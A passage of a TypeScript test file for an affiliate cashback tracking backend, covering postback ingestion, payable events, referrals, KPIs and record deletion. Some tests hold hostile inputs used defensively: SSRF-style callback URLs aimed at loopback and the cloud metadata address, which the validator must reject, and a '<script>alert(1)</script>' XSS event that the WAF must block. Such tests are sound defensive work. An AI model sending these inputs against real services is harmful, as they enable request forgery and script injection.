  assert.equal(
    shaamResolved.steps[1],
    'After Completing All The Process You Will Get Flat ₹100 Cashback..!'
  );

  // Ram sets custom payout 150 for Lakshman
  const lakshmanResolved = resolveCampaignProcessAndWarning(campaign, {
    userPayoutInr: 150,
  });
  assert.equal(
    lakshmanResolved.steps[1],
    'After Completing All The Process You Will Get Flat ₹150 Cashback..!'
  );
});

test('delete_submission and clear_database_records permanently remove selected operational records while keeping campaigns intact', async () => {
  const {
    createEmptyBackendStore,
    processTrackingSubmissionIntake,
    applyBackendStoreAction,
  } = await import('./backend-tracking-engine.ts');

  const store = createEmptyBackendStore();
  store.campaigns.push({
    ...sampleCampaigns[0],
    id: 'OFR-1',
    offerId: 'OFR-1',
    name: 'PayZapp',
    status: 'active',
  });

  await processTrackingSubmissionIntake(
    {
      campaignId: 'OFR-1',
      clickId: 'user1@okaxis',
      leadEmail: 'u1@example.com',
      userData: { upi_id: 'user1@okaxis' },
      ipAddress: '103.10.10.1',
      userAgent: 'Mozilla/5.0 (Linux; Android 14)',
    },
    store
  );
  await processTrackingSubmissionIntake(
    {
      campaignId: 'OFR-1',
      clickId: 'user2@okaxis',
      leadEmail: 'u2@example.com',
      userData: { upi_id: 'user2@okaxis' },
      ipAddress: '103.10.10.2',
      userAgent: 'Mozilla/5.0 (Linux; Android 14)',
    },
    store
  );
  assert.equal(store.submissions.length, 2);

  // Delete single submission
  const delRes = await applyBackendStoreAction(
    'delete_submission',
    { ids: [store.submissions[0].id] },
    store
  );
  assert.equal(delRes.ok, true);
  assert.equal(store.submissions.length, 1);

  // Invalid category rejected by strict allowlist
  const badClear = await applyBackendStoreAction(
    'clear_database_records',
    { categories: ['drop_everything'] },
    store
  );
  assert.equal(badClear.ok, false);

  // Valid multi-category clear wipes selected records & preserves campaigns
  const clearRes = await applyBackendStoreAction(
    'clear_database_records',
    { categories: ['submission', 'conversion', 'postback', 'payment_revenue'] },
    store
  );
  assert.equal(clearRes.ok, true);
  assert.equal(store.submissions.length, 0);
  assert.equal(store.conversions.length, 0);
  assert.equal(store.clicks.length, 0);
  assert.equal(store.payments.length, 0);
  assert.equal(store.billings.length, 0);
  assert.equal(store.campaigns.length, 1);
  assert.equal(store.campaigns[0].id, 'OFR-1');
});

test('deep inspection regressions: IPv6 private callbacks blocked, legacy non-payable events excluded in tracker mapping, conversion deletion reverts verified submission, and referral IDs stay unique', async () => {
  const {
    validateSafeOutboundCallbackUrl,
    createEmptyBackendStore,
    processTrackingSubmissionIntake,
    processTrackingPostbackIngestion,
    processReferralRegistration,
    applyBackendStoreAction,
  } = await import('./backend-tracking-engine.ts');
  const { mapConversionsToSubmissionsOneToOne } = await import('./crosx-logic.ts');

  // 1. IPv6 loopback, ULA, and IPv4-mapped metadata addresses are rejected
  assert.equal(validateSafeOutboundCallbackUrl('http://[::1]/callback').valid, false);
  assert.equal(
    validateSafeOutboundCallbackUrl('http://[::ffff:169.254.169.254]/latest/meta-data/').valid,
    false
  );
  assert.equal(validateSafeOutboundCallbackUrl('http://[fd00::1]/internal').valid, false);
  assert.equal(
    validateSafeOutboundCallbackUrl('https://partner.example.com/postback').valid,
    true
  );

  // 2. mapConversionsToSubmissionsOneToOne matches legacy CMP/OFR IDs and excludes non-payable complete_install
  const payzappCampaign: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'CMP-8811',
    offerId: 'OFR-1',
    name: 'PayZapp',
    payoutAmount: 20,
    referralPayout: 20,
    advertiserPayout: 150,
    currency: 'INR',
    exchangeRateToInr: 1,
    payableEventId: 'transaction',
    conversionEvents: [
      { id: 'ev-1', name: 'Install', identifier: 'complete_install', description: 'Install milestone', active: true },
      { id: 'ev-2', name: 'Transaction', identifier: 'transaction', description: 'Payable transaction', active: true },
    ],
    advancedOptions: {
      ...DEFAULT_ADVANCED_OPTIONS,
      referralFeaturesEnabled: true,
    },
  };

  const subs = [
    {
      id: 'SUB-101',
      campaignId: 'OFR-1',
      clickId: 'amal@okaxis',
      timestamp: '2026-12-14T10:00:00Z',
    },
  ];
  const nonPayableConvs = [
    {
      conversionId: 'conv_install_only',
      clickId: 'amal@okaxis',
      campaignId: 'CMP-8811',
      offerId: 'OFR-1',
      eventType: 'complete_install',
      status: 'approved',
      timestamp: '2026-12-14T10:05:00Z',
    },
  ];
  const mappedNonPayable = mapConversionsToSubmissionsOneToOne(subs, nonPayableConvs, [payzappCampaign]);
  assert.equal(mappedNonPayable.has('SUB-101'), false);

  const payableConvs = [
    ...nonPayableConvs,
    {
      conversionId: 'conv_txn_paid',
      clickId: 'amal@okaxis',
      campaignId: 'CMP-8811',
      offerId: 'OFR-1',
      eventType: 'transaction',
      status: 'approved',
      timestamp: '2026-12-14T10:10:00Z',
    },
  ];
  const mappedPayable = mapConversionsToSubmissionsOneToOne(subs, payableConvs, [payzappCampaign]);
  assert.equal(mappedPayable.get('SUB-101')?.conversionId, 'conv_txn_paid');

  // 3. Deleting a conversion reverts its linked verified submission back to pending
  const store = createEmptyBackendStore();
  store.campaigns.push(payzappCampaign);

  const subRes = await processTrackingSubmissionIntake(
    {
      campaignId: 'OFR-1',
      clickId: 'clk_revert_01',
      leadEmail: 'rev@example.com',
      userData: { upi_id: 'revuser@okaxis' },
      ipAddress: '103.10.10.5',
      userAgent: 'Mozilla/5.0 (Linux; Android 14)',
    },
    store
  );
  assert.equal(subRes.ok, true);

  const pbRes = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      offerId: 'OFR-1',
      clickId: 'clk_revert_01',
      event: 'transaction',
      txId: 'txn_revert_01',
      ip: '103.10.10.5',
    },
    store
  );
  assert.equal(pbRes.ok, true);
  assert.equal(store.submissions[0].status, 'verified');

  const convId = store.conversions[0].id;
  const delConvRes = await applyBackendStoreAction(
    'delete_conversion',
    { ids: [convId] },
    store
  );
  assert.equal(delConvRes.ok, true);
  assert.equal(store.conversions.length, 0);
  assert.equal(store.submissions[0].status, 'pending');

  // 4. Collision-proof referral IDs even after deletions
  const ref1 = await processReferralRegistration(
    {
      campaignId: 'OFR-1',
      referrerUser: 'Ram',
      referrerUpi: 'ram@okaxis',
      referredUser: 'Shaam',
      referredUpi: 'shaam@okaxis',
    },
    store
  );
  const ref2 = await processReferralRegistration(
    {
      campaignId: 'OFR-1',
      referrerUser: 'Ram',
      referrerUpi: 'ram@okaxis',
      referredUser: 'Lakshman',
      referredUpi: 'lakshman@okaxis',
    },
    store
  );
  assert.equal(ref1.ok, true);
  assert.equal(ref2.ok, true);
  assert.notEqual(ref1.referral?.id, ref2.referral?.id);
  assert.equal(ref1.referral?.referrerUpi, 'ram@okaxis');
  assert.equal(ref1.referral?.referredUpi, 'shaam@okaxis');
});

test('filterDeliveredConversionLedger displays delivered non-payable milestones (App_installed) in Reports while filterConfirmedConversionLedger stays payable-only', async () => {
  const {
    filterConfirmedConversionLedger,
    filterDeliveredConversionLedger,
  } = await import('./crosx-logic.ts');

  const rows = [
    {
      id: 'CNV-INST',
      eventType: 'App_installed',
      isPayableEvent: false,
      status: 'pending',
      trackingStatus: 'Delivered',
    },
    {
      id: 'CNV-ACT',
      eventType: 'account_activation',
      isPayableEvent: true,
      status: 'approved',
      trackingStatus: 'Delivered',
    },
    {
      id: 'CNV-FAIL',
      eventType: 'App_installed',
      isPayableEvent: false,
      status: 'failed',
      trackingStatus: 'Failed',
    },
  ];

  // Payable-only ledger keeps strictly confirmed payable conversions
  const payableOnly = filterConfirmedConversionLedger(rows);
  assert.deepEqual(payableOnly.map((r) => r.id), ['CNV-ACT']);

  // Delivered ledger includes tracked non-payable milestones alongside payable conversions, excluding failed attempts
  const delivered = filterDeliveredConversionLedger(rows);
  assert.deepEqual(delivered.map((r) => r.id), ['CNV-INST', 'CNV-ACT']);
});

test('User Campaign Tracker & Partner Referral Tracker surface tracked non-payable milestones (App_installed) without prematurely unlocking payouts', async () => {
  const {
    evaluateUniversalCampaignTracker,
    evaluateUniversalReferralTracker,
    hashUpiId,
  } = await import('./crosx-logic.ts');

  const camp: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'OFR-TRK-1',
    offerId: 'OFR-TRK-1',
    name: 'PayZapp Live',
    brand: 'PayZapp',
    currency: 'INR',
    exchangeRateToInr: 1,
    advertiserPayout: 150,
    payoutAmount: 60,
    referralPayout: 40,
    payableEventId: 'account_activation',
    conversionEvents: [
      { id: 'e1', name: 'App Installed', identifier: 'App_installed', description: 'Install milestone', active: true },
      { id: 'e2', name: 'Account Activation', identifier: 'account_activation', description: 'Payable event', active: true },
    ],
    advancedOptions: {
      ...DEFAULT_ADVANCED_OPTIONS,
      referralFeaturesEnabled: true,
    },
    status: 'active',
  };

  const userSub = {
    id: 'SUB-TRK-1',
    campaignId: 'OFR-TRK-1',
    offerId: 'OFR-TRK-1',
    clickId: 'test@ybl',
    subId: 'REF-PARTNER-1',
    referralId: 'REF-REC-TRK-1',
    leadEmail: 'test@example.com',
    ipAddress: '103.50.10.22',
    userData: {
      upi_id: 'test@ybl',
      upi_hash: hashUpiId('test@ybl'),
      full_name: 'Test User',
    },
    status: 'pending' as const,
    timestamp: '2026-12-15T06:00:00.000Z',
  };

  const installConv = {
    id: 'CNV-TRK-INST',
    conversionId: 'CNV-TRK-INST',
    submissionId: 'SUB-TRK-1',
    clickId: 'test@ybl',
    campaignId: 'OFR-TRK-1',
    offerId: 'OFR-TRK-1',
    eventType: 'App_installed',
    isPayableEvent: false,
    trackingStatus: 'Delivered',
    payout: 0,
    sourceCurrency: 'INR' as const,
    exchangeRateToInr: 1,
    status: 'pending' as const,
    timestamp: '2026-12-15T06:10:00.000Z',
  };

  const partnerRef = {
    id: 'REF-REC-TRK-1',
    campaignId: 'OFR-TRK-1',
    offerId: 'OFR-TRK-1',
    campaignName: 'PayZapp Live',
    referrerId: `REF-${hashUpiId('partner@okaxis').slice(0, 8)}`,
    referrerName: 'Partner Ram',
    referrerEmail: 'partner@okaxis',
    referredUserName: 'Test User',
    referredUserEmail: 'test@example.com',
    referredUpiHash: hashUpiId('test@ybl'),
    sameUpiFlagged: false,
    linkedEventIdentifier: 'account_activation',
    attributionModel: 'first_referrer' as const,
    conversionCompleted: false,
    payoutAmount: 40,
    currency: 'INR' as const,
    exchangeRateToInr: 1,
    status: 'pending' as const,
    notes: 'Click ID (UPI): test@ybl',
    createdAt: '2026-12-15T06:00:00.000Z',
  };

  // 1. After Install arrives (before Account Activation): User Tracker shows Install milestone, keeps payout locked
  const userAfterInstall = evaluateUniversalCampaignTracker(
    { campaignIdOrOfferId: 'OFR-TRK-1', rawUpiId: 'test@ybl' },
    {
      campaigns: [camp],
      submissions: [userSub],
      conversions: [installConv],
      payments: [],
    }
  );
  assert.equal(userAfterInstall.ok, true);
  assert.equal(userAfterInstall.timeline.length, 4);
  assert.equal(userAfterInstall.timeline[1].eventName, 'Milestone Tracked · App Installed');
  assert.equal(userAfterInstall.timeline[1].status, 'completed');
  assert.equal(userAfterInstall.timeline[1].timestamp, '2026-12-15T06:10:00.000Z');
  assert.equal(userAfterInstall.conversionId, null);
  assert.equal(userAfterInstall.payoutStatusLabel, 'Pending Conversion');
  assert.equal(
    userAfterInstall.currentEventStatus,
    'App Installed Tracked · Awaiting Account Activation'
  );

  // 2. Partner Referral Tracker also displays the referred user's Install milestone while keeping qualification pending
  const refAfterInstall = evaluateUniversalReferralTracker(
    {
      campaignIdOrOfferId: 'OFR-TRK-1',
      referrerName: 'Partner Ram',
      referrerUpiId: 'partner@okaxis',
    },
    {
      campaigns: [camp],
      referrals: [partnerRef],
      submissions: [userSub],
      conversions: [installConv],
      payments: [],
    }
  );
  assert.equal(refAfterInstall.ok, true);
  assert.equal(refAfterInstall.authorizedRecords.length, 1);
  const rec = refAfterInstall.authorizedRecords[0];
  assert.equal(rec.timeline.length, 4);
  assert.equal(rec.timeline[1].eventName, 'Milestone Tracked · App Installed');
  assert.equal(rec.timeline[1].status, 'completed');
  assert.equal(rec.qualificationStatus, 'Pending Milestone');
  assert.equal(rec.payoutEligibilityStatus, 'Not Yet Eligible');
  assert.equal(
    rec.latestEventName,
    'App Installed Tracked · Awaiting Account Activation'
  );

  // 3. Once Account Activation arrives, payable conversion confirms & unlocks eligibility
  const activationConv = {
    id: 'CNV-TRK-ACT',
    conversionId: 'CNV-TRK-ACT',
    submissionId: 'SUB-TRK-1',
    clickId: 'test@ybl',
    campaignId: 'OFR-TRK-1',
    offerId: 'OFR-TRK-1',
    eventType: 'account_activation',
    isPayableEvent: true,
    trackingStatus: 'Delivered',
    payout: 60,
    sourceCurrency: 'INR' as const,
    exchangeRateToInr: 1,
    status: 'approved' as const,
    timestamp: '2026-12-15T06:20:00.000Z',
  };
  const userAfterPayable = evaluateUniversalCampaignTracker(
    { campaignIdOrOfferId: 'OFR-TRK-1', rawUpiId: 'test@ybl' },
    {
      campaigns: [camp],
      submissions: [userSub],
      conversions: [installConv, activationConv],
      payments: [],
    }
  );
  assert.equal(userAfterPayable.conversionId, 'CNV-TRK-ACT');
  assert.equal(userAfterPayable.timeline.length, 4);
  assert.equal(userAfterPayable.timeline[1].status, 'completed');
  assert.equal(userAfterPayable.timeline[2].status, 'completed');
  assert.equal(userAfterPayable.payoutStatusLabel, 'Eligible (Pending Settlement)');
});

test('Any safe event (Install, Registration, or random custom event) tracks with HTTP 200, auto-assigns live UTC timestamp when omitted/{timestamp}, appears in Reports & Trackers, preserves ₹0 non-payable accounting, and still blocks WAF payloads', async () => {
  const {
    filterDeliveredConversionLedger,
    filterConfirmedConversionLedger,
    evaluateUniversalCampaignTracker,
    evaluateUniversalReferralTracker,
    hashUpiId,
  } = await import('./crosx-logic.ts');
  const {
    createEmptyBackendStore,
    processTrackingPostbackIngestion,
  } = await import('./backend-tracking-engine.ts');

  const store = createEmptyBackendStore();
  const camp: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'OFR-ANY-1',
    offerId: 'OFR-ANY-1',
    name: 'Universal Event Live Offer',
    brand: 'PayZapp',
    currency: 'INR',
    exchangeRateToInr: 1,
    advertiserPayout: 200,
    payoutAmount: 80,
    referralPayout: 50,
    conversions: 0,
    revenue: 0,
    payoutTotal: 0,
    payableEventId: 'account_activation',
    conversionEvents: [
      { id: 'e1', name: 'App Installed', identifier: 'App_installed', description: 'Install', active: true },
      { id: 'e2', name: 'Account Activation', identifier: 'account_activation', description: 'Payable', active: true },
    ],
    advancedOptions: {
      ...DEFAULT_ADVANCED_OPTIONS,
      referralFeaturesEnabled: true,
    },
    status: 'active',
  };
  store.campaigns = [camp];
  const partnerCode = `REF-${hashUpiId('vikram@okaxis').slice(0, 8)}`;
  store.submissions = [
    {
      id: 'SUB-ANY-1',
      campaignId: 'OFR-ANY-1',
      campaignName: camp.name,
      offerId: 'OFR-ANY-1',
      clickId: 'test@ybl',
      subId: partnerCode,
      source: 'direct',
      country: 'IN',
      referralId: 'REF-ANY',
      referralStatus: 'pending',
      templateId: 'TPL-1',
      templateName: 'Aurora Glass',
      os: 'Android',
      device: 'Mobile',
      ipAddress: '45.64.222.179',
      leadEmail: 'user@example.com',
      payloadSummary: 'test@ybl',
      userData: { upi_id: 'test@ybl', upi_hash: hashUpiId('test@ybl'), full_name: 'Test User' },
      status: 'pending',
      timestamp: '2026-12-15T06:00:00.000Z',
    },
  ];
  store.referrals = [
    {
      id: 'REF-ANY',
      referrerId: partnerCode,
      referrerName: 'Partner Vikram',
      referrerEmail: 'vikram@okaxis',
      referrerUpi: 'vikram@okaxis',
      referredUserName: 'Test User',
      referredUserEmail: 'user@example.com',
      referredUpi: 'test@ybl',
      referredUpiHash: hashUpiId('test@ybl'),
      campaignId: 'OFR-ANY-1',
      campaignName: camp.name,
      offerId: 'OFR-ANY-1',
      linkedEventIdentifier: 'account_activation',
      attributionModel: 'first_referrer',
      payoutAmount: 50,
      currency: 'INR',
      exchangeRateToInr: 1,
      conversionCompleted: false,
      sameUpiFlagged: false,
      status: 'pending',
      notes: 'Click ID (UPI): test@ybl',
      createdAt: '2026-12-15T06:00:00.000Z',
    },
  ];
  store.conversions = [];

  const beforeMs = Date.now();

  // 1. Fire Install with unreplaced {timestamp} macro (exact external Test Postback pattern)
  const installRes = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'Test@ybl',
      offerId: 'OFR-ANY-1',
      event: 'App_installed',
      payout: 0,
      txnId: 'TEST-INST-001',
      timestamp: '{timestamp}',
      ip: '45.64.222.179',
    },
    store
  );
  assert.equal(installRes.ok, true);
  assert.equal(installRes.statusCode, 200);
  assert.equal(installRes.conversion?.isPayableEvent, false);
  assert.equal(installRes.conversion?.payout, 0);
  assert.equal(installRes.conversion?.revenue, 0);
  assert.equal(installRes.evaluation.normalizedEvent.timestampDefaulted, true);
  const installTs = Date.parse(installRes.conversion?.timestamp || '');
  assert.ok(installTs >= beforeMs - 1000 && installTs <= Date.now() + 5000);

  // 2. Fire Registration with omitted timestamp
  const regRes = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'Test@ybl',
      offerId: 'OFR-ANY-1',
      event: 'Registration',
      txnId: 'TEST-REG-001',
      ip: '45.64.222.179',
    },
    store
  );
  assert.equal(regRes.ok, true);
  assert.equal(regRes.statusCode, 200);
  assert.equal(regRes.conversion?.isPayableEvent, false);
  assert.equal(regRes.evaluation.normalizedEvent.timestampDefaulted, true);

  // 3. Fire a completely random/unregistered custom event with omitted timestamp
  const randomRes = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'Test@ybl',
      offerId: 'OFR-ANY-1',
      event: 'random_video_kyc_step_99',
      txnId: 'TEST-RND-001',
      ip: '45.64.222.179',
    },
    store
  );
  assert.equal(randomRes.ok, true);
  assert.equal(randomRes.statusCode, 200);
  assert.equal(randomRes.conversion?.eventType, 'random_video_kyc_step_99');
  assert.equal(randomRes.conversion?.isPayableEvent, false);
  assert.equal(randomRes.conversion?.payout, 0);
  assert.equal(randomRes.conversion?.revenue, 0);
  assert.equal(randomRes.conversion?.trackingStatus, 'Delivered');
  assert.equal(randomRes.evaluation.normalizedEvent.timestampDefaulted, true);
  const randomTs = Date.parse(randomRes.conversion?.timestamp || '');
  assert.ok(randomTs >= beforeMs - 1000 && randomTs <= Date.now() + 5000);

  // Reports -> Conversion ledger displays ALL 3 events, while payable-only KPIs stay strictly 0
  const deliveredLedger = filterDeliveredConversionLedger(store.conversions);
  assert.equal(deliveredLedger.length, 3);
  assert.deepEqual(
    new Set(deliveredLedger.map((c) => c.eventType)),
    new Set(['App_installed', 'Registration', 'random_video_kyc_step_99'])
  );
  assert.equal(filterConfirmedConversionLedger(store.conversions).length, 0);
  // All 3 delivered non-rejected events count as 3 conversions while Revenue & Payout stay ₹0
  assert.equal(store.campaigns[0].conversions, 3);
  assert.equal(store.campaigns[0].revenue, 0);
  assert.equal(store.campaigns[0].payoutTotal, 0);

  // User Campaign Tracker & Partner Referral Tracker both show all 3 tracked milestones without prematurely unlocking payouts
  const userTrack = evaluateUniversalCampaignTracker(
    { campaignIdOrOfferId: 'OFR-ANY-1', rawUpiId: 'test@ybl' },
    {
      campaigns: store.campaigns,
      submissions: store.submissions,
      conversions: store.conversions,
      payments: [],
    }
  );
  assert.equal(userTrack.ok, true);
  const userStepNames = userTrack.timeline.map((t) => t.eventName);
  assert.ok(userStepNames.some((n) => n.includes('App Installed')));
  assert.ok(userStepNames.some((n) => n.includes('Registration')));
  assert.ok(userStepNames.some((n) => n.includes('Random Video Kyc Step 99')));
  assert.equal(userTrack.payoutStatusLabel, 'Pending Conversion');

  const refTrack = evaluateUniversalReferralTracker(
    { campaignIdOrOfferId: 'OFR-ANY-1', referrerName: 'Partner Vikram', referrerUpiId: 'vikram@okaxis' },
    {
      campaigns: store.campaigns,
      referrals: store.referrals,
      submissions: store.submissions,
      conversions: store.conversions,
      payments: [],
    }
  );
  assert.equal(refTrack.ok, true);
  assert.equal(refTrack.authorizedRecords.length, 1);
  assert.equal(refTrack.authorizedRecords[0].payoutEligibilityStatus, 'Not Yet Eligible');
  assert.ok(
    refTrack.authorizedRecords[0].timeline.some((t) =>
      t.eventName.includes('Random Video Kyc Step 99')
    )
  );

  // 4. Payable event with omitted timestamp also auto-fills live UTC timestamp and credits payout/revenue
  const payableRes = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'Test@ybl',
      offerId: 'OFR-ANY-1',
      event: 'account_activation',
      txnId: 'TEST-ACT-001',
      timestamp: '{timestamp}',
      ip: '45.64.222.179',
    },
    store
  );
  assert.equal(payableRes.ok, true);
  assert.equal(payableRes.statusCode, 200);
  assert.equal(payableRes.conversion?.isPayableEvent, true);
  assert.equal(payableRes.conversion?.payout, 80);
  assert.equal(payableRes.conversion?.revenue, 200);
  assert.equal(payableRes.evaluation.normalizedEvent.timestampDefaulted, true);
  assert.equal(filterDeliveredConversionLedger(store.conversions).length, 4);
  assert.equal(filterConfirmedConversionLedger(store.conversions).length, 1);

  // 5. Malicious XSS/SQLi event payloads are STILL strictly blocked by WAF (403)
  const xssEventRes = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'Test@ybl',
      offerId: 'OFR-ANY-1',
      event: '<script>alert(1)</script>',
      txnId: 'TEST-XSS-001',
      ip: '45.64.222.179',
    },
    store
  );
  assert.equal(xssEventRes.ok, false);
  assert.equal(xssEventRes.statusCode, 403);

  // 6. Real-time Postback Delivery Monitor telemetry logs capture HTTP 200, missing-timestamp auto-fill, and 403 WAF blocks
  const http200Logs = store.trackingTelemetryLogs.filter((l) => l.statusCode === 200);
  const autoTsLogs = http200Logs.filter((l) => l.timestampAutoFilled === true);
  const wafBlockedLogs = store.trackingTelemetryLogs.filter(
    (l) => l.statusCode === 403 && l.outcome === 'waf_blocked'
  );
  assert.equal(http200Logs.length, 4);
  assert.equal(autoTsLogs.length, 4);
  assert.equal(wafBlockedLogs.length, 1);
});

test('Hybrid Suffix multi-submission (UserUPI__1, UserUPI__2), Referrer UPI in sub1, Total Leads KPI, and strict Campaign Payout override', async () => {
  const {
    createEmptyBackendStore,
    applyBackendStoreAction,
    processTrackingSubmissionIntake,
    processTrackingPostbackIngestion,
  } = await import('./backend-tracking-engine.ts');
  const {
    DEFAULT_ADVANCED_OPTIONS,
    calculateDashboardKPIs,
    evaluateUniversalCampaignTracker,
    matchCrmRowsAgainstReports,
    parseCompositeClickId,
  } = await import('./crosx-logic.ts');

  const store = createEmptyBackendStore();
  await applyBackendStoreAction(
    'add_campaign',
    {
      id: 'CMP-HYBRID-1',
      offerId: 'OFR-HYBRID-1',
      name: 'Upstox Hybrid Offer',
      brand: 'Upstox',
      category: 'Demat',
      description: 'Multi-IP CPR offer with lead & payable events',
      status: 'active',
      startDate: '2026-01-01',
      endDate: '2026-12-31',
      totalCap: 5000,
      unlimitedCap: false,
      logoAsset: null,
      trackingMethod: 'S2S',
      trackingUrl: 'https://advertiser.example/click?oid=101&c={c}&x={x}',
      clickTrackingEnabled: true,
      conversionTrackingEnabled: true,
      attributionWindowDays: 30,
      attributionModel: 'last_touch',
      conversionEvents: [
        {
          id: 'evt_install',
          name: 'App Installed',
          identifier: 'App_installed',
          description: 'Lead event',
          active: true,
          payoutMappingInr: 0,
        },
        {
          id: 'evt_activated',
          name: 'Account Activated',
          identifier: 'Account_Activated',
          description: 'Payable event',
          active: true,
          payoutMappingInr: 120,
        },
      ],
      eventAlerts: [],
      templateId: 'TPL-MIDNIGHT',
      payoutType: 'CPA',
      advertiserPayout: 300,
      payoutAmount: 120,
      referralPayout: 40,
      currency: 'INR',
      exchangeRateToInr: 1,
      payableEventId: 'Account_Activated',
      leadEventId: 'App_installed',
      conversionCondition: 'Account Activated',
      dailyCap: 500,
      advancedOptions: {
        ...DEFAULT_ADVANCED_OPTIONS,
        referralFeaturesEnabled: true,
        referralLinkedEventId: 'Account_Activated',
      },
      clicks: 0,
      conversions: 0,
      revenue: 0,
      payoutTotal: 0,
      createdAt: '2026-12-15',
    },
    store
  );

  // Register a partner referral tracker so server-side resolution maps REF-PARTNER-9 -> partner.ref@ybl
  store.trackers.push({
    id: 'TRK-REF-9',
    name: 'Partner Ref Split',
    campaignId: 'CMP-HYBRID-1',
    offerId: 'OFR-HYBRID-1',
    campaignName: 'Upstox Hybrid Offer',
    trackingMethod: 'S2S',
    partnerSource: 'Referral Split',
    primarySubIdParam: 'sub1',
    secondarySubIds: [],
    trackingUrl: 'https://advertiser.example/click?oid=101&c={c}&x={x}',
    postbackCallbackUrl: `crosx-refsplit://${encodeURIComponent(
      JSON.stringify({
        shortCode: 'REF-PARTNER-9',
        referralId: 'REF-PARTNER-9',
        referrerUpi: 'partner.ref@ybl',
      })
    )}`,
    status: 'active',
    clicks: 0,
    conversions: 0,
    referralConversions: 0,
    avgLatencyMs: 12,
    trackedPayoutInr: 0,
    lastPingAt: '2026-12-15T10:00:00Z',
    createdAt: '2026-12-15',
  });

  // 1. First submission from IP-A -> allocates amal@ptsbi__1 and resolves Referrer UPI into sub1 (x)
  const sub1 = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-HYBRID-1',
      userName: 'Amal',
      upiId: 'Amal@ptsbi',
      subId: 'REF-PARTNER-9',
      referralId: 'REF-PARTNER-9',
      ipAddress: '103.21.58.11',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(sub1.ok, true);
  assert.equal(sub1.clickId, 'amal@ptsbi__1');
  assert.equal(sub1.subId, 'partner.ref@ybl');
  assert.equal(
    sub1.redirectUrl,
    'https://advertiser.example/click?oid=101&c=amal%40ptsbi__1&x=partner.ref%40ybl'
  );

  // 2. Accidental double-click with SAME UPI + SAME IP -> deduplicated back to amal@ptsbi__1
  const sub1Dup = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-HYBRID-1',
      userName: 'Amal',
      upiId: 'Amal@ptsbi',
      subId: 'REF-PARTNER-9',
      referralId: 'REF-PARTNER-9',
      ipAddress: '103.21.58.11',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(sub1Dup.ok, true);
  assert.equal(sub1Dup.clickId, 'amal@ptsbi__1');
  assert.equal(sub1Dup.submission?.id, sub1.submission?.id);
  assert.equal(store.submissions.length, 1);

  // 3. Second legitimate CPR submission with SAME UPI + NEW IP -> allocates amal@ptsbi__2
  const sub2 = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-HYBRID-1',
      userName: 'Amal',
      upiId: 'Amal@ptsbi',
      subId: 'REF-PARTNER-9',
      referralId: 'REF-PARTNER-9',
      ipAddress: '49.36.112.88',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(sub2.ok, true);
  assert.equal(sub2.clickId, 'amal@ptsbi__2');
  assert.notEqual(sub2.submission?.id, sub1.submission?.id);
  assert.equal(store.submissions.length, 2);
  assert.deepEqual(parseCompositeClickId('amal@ptsbi__2'), {
    raw: 'amal@ptsbi__2',
    baseUpi: 'amal@ptsbi',
    suffix: '2',
    sequence: 2,
    isComposite: true,
  });

  // 4. Lead event (App_installed) on amal@ptsbi__1 -> increments Total Leads ONLY (Revenue ₹0, Conversions 0)
  const leadRes = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'amal@ptsbi__1',
      subId: 'partner.ref@ybl',
      offerId: 'OFR-HYBRID-1',
      event: 'App_installed',
      payout: 9999, // bogus advertiser payout macro MUST be ignored
      txnId: 'TXN-HYBRID-LEAD-1',
      ip: '45.64.222.10',
    },
    store
  );
  assert.equal(leadRes.ok, true);
  assert.equal(leadRes.statusCode, 200);
  assert.equal(leadRes.conversion?.isPayableEvent, false);
  assert.equal(leadRes.conversion?.revenue, 0);
  assert.equal(leadRes.conversion?.payout, 0);

  const kpisAfterLead = calculateDashboardKPIs(
    store.campaigns,
    store.settings.exchangeRates,
    {
      submissions: store.submissions,
      conversions: store.conversions,
    }
  );
  assert.equal(kpisAfterLead.totalLeads, 1);
  assert.equal(kpisAfterLead.totalConversions, 1);
  assert.equal(kpisAfterLead.totalRevenue, 0);

  // 5. Payable conversion on amal@ptsbi__1 with bogus &payout=9999 -> Revenue strictly uses Campaign's ₹300!
  const conv1 = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'amal@ptsbi__1',
      subId: 'partner.ref@ybl',
      offerId: 'OFR-HYBRID-1',
      event: 'Account_Activated',
      payout: 9999, // MUST be ignored in favor of Campaign advertiserPayout (₹300)
      txnId: 'TXN-HYBRID-PAY-1',
      ip: '45.64.222.10',
    },
    store
  );
  assert.equal(conv1.ok, true);
  assert.equal(conv1.statusCode, 200);
  assert.equal(conv1.conversion?.revenue, 300);
  assert.equal(conv1.conversion?.payout, 120);
  assert.equal(conv1.matchedSubmissionId, sub1.submission?.id);
  assert.equal(conv1.evaluation.normalizedEvent.clientSuppliedPayoutIgnored, true);

  // 6. Payable conversion on amal@ptsbi__2 -> succeeds independently & binds 1:1 to sub2!
  const conv2 = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'amal@ptsbi__2',
      subId: 'partner.ref@ybl',
      offerId: 'OFR-HYBRID-1',
      event: 'Account_Activated',
      payout: 1, // bogus low advertiser payout macro MUST also be ignored -> strictly ₹300
      txnId: 'TXN-HYBRID-PAY-2',
      ip: '45.64.222.10',
    },
    store
  );
  assert.equal(conv2.ok, true);
  assert.equal(conv2.statusCode, 200);
  assert.equal(conv2.conversion?.revenue, 300);
  assert.equal(conv2.conversion?.payout, 120);
  assert.equal(conv2.matchedSubmissionId, sub2.submission?.id);

  // 7. Replaying Account_Activated on amal@ptsbi__1 is blocked as 409 duplicate
